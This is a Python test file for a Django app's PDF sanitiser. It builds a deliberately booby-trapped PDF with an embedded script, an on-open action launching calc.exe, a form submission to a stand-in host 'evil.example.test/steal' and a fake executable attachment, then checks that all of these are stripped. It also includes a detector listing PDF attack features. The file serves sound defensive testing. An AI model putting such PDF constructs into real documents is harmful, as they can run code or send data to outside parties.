"""
Uploaded PDFs lose everything that can act on its own (security audit point 12):
scripts, automatic and dangerous actions, embedded files and media. Plain
links stay. A PDF that cannot be read is refused, and production refuses to
start with the development stand-in virus scanner.
"""

import io
import os
import subprocess
import sys
from pathlib import Path

import pytest
from pypdf import PdfReader, PdfWriter
from pypdf.generic import (
    ArrayObject, DictionaryObject, FloatObject, IndirectObject, NameObject, TextStringObject,
)

from apps.catalog.tests.factories import individual_host
from apps.media.compress import PDF_ACTIVE_ACTIONS, PDF_ACTIVE_ANNOTATIONS, InvalidPdf, compress_pdf
from apps.media.models import MediaAsset
from apps.media.storage import LocalStorage
from conftest import client_for

from .test_media import full_upload

pytestmark = pytest.mark.django_db
SCRIPT = "app.alert('bladus-test-script')"


@pytest.fixture(autouse=True)
def _local_media(settings, tmp_path):
    settings.MEDIA_STORAGE_BACKEND = "local"
    settings.MEDIA_LOCAL_ROOT = str(tmp_path)
    settings.MEDIA_SCANNER = "apps.media.scanning.StubScanner"


def _action(kind: str, **extra) -> DictionaryObject:
    action = DictionaryObject({NameObject("/Type"): NameObject("/Action"), NameObject("/S"): NameObject(kind)})
    for key, value in extra.items():
        action[NameObject(f"/{key}")] = TextStringObject(value)
    return action


def _link(writer, page, action) -> None:
    rect = ArrayObject([FloatObject(10), FloatObject(10), FloatObject(100), FloatObject(30)])
    annot = DictionaryObject({
        NameObject("/Type"): NameObject("/Annot"), NameObject("/Subtype"): NameObject("/Link"),
        NameObject("/Rect"): rect, NameObject("/A"): action,
    })
    page.setdefault(NameObject("/Annots"), ArrayObject()).append(writer._add_object(annot))


def booby_trapped_pdf(password: str | None = None) -> bytes:
    """One page with every kind of active content, plus one harmless web link."""
    writer = PdfWriter()
    page = writer.add_blank_page(600, 800)
    writer.add_js(SCRIPT)                                                             # document script
    writer._root_object[NameObject("/OpenAction")] = _action("/Launch", F="calc.exe")  # runs on opening
    page[NameObject("/AA")] = DictionaryObject({NameObject("/O"): _action("/JavaScript", JS=SCRIPT)})
    _link(writer, page, _action("/JavaScript", JS=SCRIPT))
    _link(writer, page, _action("/SubmitForm", F="https://evil.example.test/steal"))
    _link(writer, page, _action("/URI", URI="https://bladus.dz/help"))                 # harmless: kept
    writer.add_attachment("invoice.exe", b"MZ-pretend-program")
    sound = DictionaryObject({NameObject("/Type"): NameObject("/Annot"), NameObject("/Subtype"): NameObject("/Sound"),
                              NameObject("/Rect"): ArrayObject([FloatObject(0)] * 4)})
    page[NameObject("/Annots")].append(writer._add_object(sound))
    if password:
        writer.encrypt(user_password=password, owner_password="owner-" + password)
    out = io.BytesIO()
    writer.write(out)
    return out.getvalue()


def active_parts(data: bytes) -> list[str]:
    """Every script, active action, attachment or active annotation left in a PDF."""
    reader = PdfReader(io.BytesIO(data))
    found, seen = [], set()

    def walk(value):
        if isinstance(value, IndirectObject):
            if (value.idnum, value.generation) in seen:
                return
            seen.add((value.idnum, value.generation))
            value = value.get_object()
        if isinstance(value, DictionaryObject):
            for key in ("/JS", "/AA", "/OpenAction", "/EmbeddedFiles", "/JavaScript", "/XFA"):
                if key in value:
                    found.append(key)
            if value.get("/S") in PDF_ACTIVE_ACTIONS:
                found.append(str(value["/S"]))
            if value.get("/Subtype") in PDF_ACTIVE_ANNOTATIONS:
                found.append(str(value["/Subtype"]))
            for child in value.values():
                walk(child)
        elif isinstance(value, ArrayObject):
            for child in value:
                walk(child)

    walk(reader.trailer["/Root"])
    return found


def uri_links(data: bytes) -> list[str]:
    page = PdfReader(io.BytesIO(data)).pages[0]
    return [str(a.get_object()["/A"]["/URI"]) for a in page.get("/Annots", [])
            if "/A" in a.get_object() and a.get_object()["/A"].get("/S") == "/URI"]


def test_the_test_pdf_really_is_booby_trapped():
    found = set(active_parts(booby_trapped_pdf()))
    assert {"/JavaScript", "/OpenAction", "/AA", "/Launch", "/SubmitForm", "/EmbeddedFiles", "/Sound"} <= found


def test_scripts_actions_attachments_and_media_are_removed_links_kept():
    cleaned = compress_pdf(booby_trapped_pdf())
    assert active_parts(cleaned) == []
    assert b"bladus-test-script" not in cleaned and b"MZ-pretend-program" not in cleaned
    assert uri_links(cleaned) == ["https://bladus.dz/help"]
    assert len(PdfReader(io.BytesIO(cleaned)).pages) == 1


def test_password_locked_pdf_is_refused_but_owner_only_lock_is_cleaned():
    with pytest.raises(InvalidPdf):
        compress_pdf(booby_trapped_pdf(password="open-sesame"))
    writer = PdfWriter()
    writer.add_blank_page(600, 800)
    writer.add_js(SCRIPT)
    writer.encrypt(user_password="", owner_password="owner-only")  # opens without a password
    out = io.BytesIO()
    writer.write(out)
    assert active_parts(compress_pdf(out.getvalue())) == []


def test_upload_stores_the_cleaned_pdf_and_refuses_an_unreadable_one():
    host, owner = individual_host()
    client = client_for(owner, host)
    media = full_upload(client, booby_trapped_pdf(), purpose="document", mime="application/pdf", filename="id.pdf")
    assert media["status"] == "ready", media
    asset = MediaAsset.objects.get(pk=media["id"])
    assert active_parts(LocalStorage().read(asset.bucket, asset.storage_key)) == []

    broken = full_upload(client, b"%PDF-1.7\n" + os.urandom(2000), purpose="document",
                         mime="application/pdf", filename="broken.pdf")
    assert broken["status"] == "rejected" and broken["rejection_code"] == "invalid_document"


@pytest.mark.parametrize("scanner, starts", [
    ("apps.media.scanning.StubScanner", False),
    ("", False),
    ("apps.media.scanning.ClamdScanner", True),
])
def test_production_refuses_to_start_with_the_stand_in_scanner(scanner, starts):
    env = {
        **os.environ, "DJANGO_DEBUG": "False", "MEDIA_UPLOADS_ENABLED": "True", "MEDIA_SCANNER": scanner,
        "DJANGO_SECRET_KEY": "test-only-" + "x" * 50, "HASH_PEPPER": "test-only-pepper-" + "y" * 30,
        "INTEGRATION_KEYS": "test-only-integration-key-0123456789", "MEDIA_STORAGE_BACKEND": "cloudinary",
        "CLOUDINARY_URL": "cloudinary://k:s@demo", "MEDIA_UPLOAD_BASE_URL": "https://api.example.test",
        "DATABASE_URL": "sqlite:///unused.sqlite3", "DJANGO_SETTINGS_MODULE": "backend.settings",
    }
    run = subprocess.run([sys.executable, "-c", "import django; django.setup()"], env=env, capture_output=True,
                         text=True, cwd=Path(__file__).resolve().parents[3], timeout=120)
    assert (run.returncode == 0) is starts, run.stderr[-400:]
    if not starts:
        assert "Set MEDIA_SCANNER to a real virus scanner" in run.stderr
